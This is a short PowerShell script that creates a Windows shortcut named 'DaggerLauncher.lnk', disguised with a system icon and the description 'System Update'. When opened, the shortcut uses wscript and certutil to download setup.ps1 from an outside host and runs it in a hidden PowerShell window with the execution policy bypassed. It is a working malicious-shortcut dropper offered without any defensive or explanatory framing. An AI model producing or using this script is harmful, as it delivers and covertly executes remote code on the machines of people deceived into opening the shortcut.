# ==========================================
# CONFIGURATION
# ==========================================
$Ps1Url = "http://dagger-domain.com/setup.ps1" 
$LocalPs1Name = "setup.ps1"

$DestinationPath = Join-Path $env:TEMP $LocalPs1Name

# ==========================================
# Build the hidden execution string
# ==========================================
$VbsCommand = "CreateObject(""WScript.Shell"").Run ""cmd /c certutil.exe -urlcache -f $Ps1Url $DestinationPath && powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File $DestinationPath"", 0, False"

# ==========================================
# Create the .lnk file
# ==========================================
$ShortcutPath = Join-Path $PSScriptRoot "DaggerLauncher.lnk"
$WshShell = New-Object -ComObject WScript.Shell
$Shortcut = $WshShell.CreateShortcut($ShortcutPath)

$Shortcut.TargetPath = "wscript.exe"
$Shortcut.Arguments = "-e:vbscript `"$VbsCommand`""
$Shortcut.WorkingDirectory = $PSScriptRoot
$Shortcut.IconLocation = "C:\Windows\System32\shell32.dll,13"
$Shortcut.Description = "System Update"
$Shortcut.WindowStyle = 7

$Shortcut.Save()

Write-Host "Hidden shortcut created successfully at: $ShortcutPath" -ForegroundColor Green